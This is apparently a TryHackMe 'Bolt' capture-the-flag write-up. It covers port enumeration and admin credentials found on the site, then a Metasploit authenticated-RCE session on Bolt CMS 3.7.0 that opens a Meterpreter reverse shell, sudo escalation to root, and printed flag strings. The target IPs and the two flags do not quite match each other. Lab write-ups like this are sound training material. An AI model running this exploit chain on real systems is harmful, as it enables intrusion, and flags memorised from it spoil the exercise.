TryHackMe - Bolt

Enumeration
Port 22 open - OpenSSH 7.6p1 Ubuntu
Port 80 open - Apache httpd 2.4.29
Port 8000 open - PHP 7.2.32-1 / Bolt CMS
Homepage discloses admin username: bolt (Jake)
CMS identified as Bolt CMS 3.7.0
nmap -sS -n -Pn 10.112.159.52 -sV
Credentials
Username: bolt
Password: boltadmin123
Login at:

http://10.112.159.52:8000/bolt/login
Exploitation - Bolt CMS 3.7.0 Authenticated RCE
Used Metasploit module exploit/unix/webapp/bolt_authenticated_rce
EDB-ID: 48296

msfconsole
use exploit/unix/webapp/bolt_authenticated_rce
set RHOSTS 10.113.132.207
set LHOST 192.168.154.142
set USERNAME bolt
set PASSWORD boltadmin123
run
The exploit changes the /bolt/profile username to a PHP $_GET variable, creates a .php file in /files/, triggers it to get a Meterpreter shell, then reverts the profile.

Got shell as bolt.

Privilege Escalation
Checked sudo permissions:

sudo -l
Result:

User root may run the following commands on bolt:
    (ALL : ALL) ALL
Full sudo access, escalated to root:

sudo su
Flag
Root: THM{wh0_d035nt_l0ve5_b01t_r1gh7?}
Found in /home:

pwd
/home/bolt/public/files
cd /home
ls -la
cat flag.txt
THM{wh0_d035nt_l0ve5_b0l7_r1gh7?}

Root Cause
Weak admin credentials on Bolt CMS 3.7.0 allowed authenticated RCE, plus user bolt had unrestricted sudo (ALL : ALL) ALL allowing full root access.

